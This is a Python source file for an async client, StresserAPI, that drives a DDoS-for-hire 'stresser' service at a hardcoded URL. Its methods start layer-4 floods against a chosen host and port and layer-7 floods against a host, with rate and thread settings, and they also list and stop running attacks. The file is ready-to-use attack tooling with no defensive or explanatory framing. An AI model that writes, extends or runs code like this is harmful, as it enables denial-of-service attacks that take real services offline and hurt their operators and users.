import aiohttp
import asyncio
import logging
import time

log = logging.getLogger(__name__)

class StresserAPI:
    def __init__(self, base_url: str, api_key: str, timeout: int = 15):
        self.base_url = "https://api.shutdown.is"
        self.api_key = api_key
        self.timeout = aiohttp.ClientTimeout(total=timeout)
        self._session: aiohttp.ClientSession | None = None
        self._methods_cache = None
        self._cache_time = 0

    async def _get_session(self) -> aiohttp.ClientSession:
        if self._session is None or self._session.closed:
            self._session = aiohttp.ClientSession(timeout=self.timeout)
        return self._session

    async def close(self):
        if self._session and not self._session.closed:
            await self._session.close()

    async def _request(self, method: str, path: str, params: dict | None = None) -> dict:
        url = f"{self.base_url}{path}"
        session = await self._get_session()

        for attempt in range(3):
            try:
                async with session.request(method, url, params=params) as resp:
                    text = await resp.text()
                    try:
                        data = await resp.json(content_type=None)
                    except Exception:
                        data = {"raw": text}

                    if resp.status in (200, 201, 202):
                        return {"ok": True, "status": resp.status, "data": data}

                    if resp.status == 429 and attempt < 2:
                        wait = int(resp.headers.get("Retry-After", 2))
                        log.warning(f"Rate limited, waiting {wait}s")
                        await asyncio.sleep(wait)
                        continue

                    return {"ok": False, "status": resp.status, "data": data, "error": text[:500]}

            except asyncio.TimeoutError:
                if attempt < 2:
                    await asyncio.sleep(2 ** attempt)
                    continue
                return {"ok": False, "status": 0, "error": "Request timeout"}
            except aiohttp.ClientError as e:
                if attempt < 2:
                    await asyncio.sleep(2 ** attempt)
                    continue
                return {"ok": False, "status": 0, "error": f"Connection error: {e}"}

        return {"ok": False, "status": 0, "error": "Unbekannter Fehler"}

    async def get_methods(self) -> list:
        """Holt alle verfügbaren Methoden von der API (mit 5 Min Cache)."""
        if self._methods_cache and (time.time() - self._cache_time) < 300:
            return self._methods_cache

        res = await self._request("GET", "/api/v1/methods")
        if res["ok"]:
            self._methods_cache = res["data"].get("data", [])
            self._cache_time = time.time()
            return self._methods_cache
        return []

    async def start_l4(self, host: str, port: int, method: str, time: int, pps: int = 1000, threads: int = 1) -> dict:
        params = {
            "api_key": self.api_key,
            "host": host,
            "port": port,
            "method": method,
            "time": time,
            "concurrents": 1,
            "pps": pps,
            "threads": threads,
        }
        return await self._request("GET", "/api/v1/start", params=params)

    async def start_l7(self, host: str, method: str, time: int, power: int = 50, rps: int = 100) -> dict:
        params = {
            "api_key": self.api_key,
            "host": host,
            "method": method,
            "time": time,
            "concurrents": 1,
            "power": power,
            "rps": rps,
            "geo": "all"
        }
        return await self._request("GET", "/api/v1/startl7", params=params)

    async def get_running(self) -> dict:
        params = {"api_key": self.api_key}
        return await self._request("GET", "/api/v1/running", params=params)

    async def stop_attack(self) -> dict:
        params = {"api_key": self.api_key}
        return await self._request("POST", "/api/v1/stop", params=params)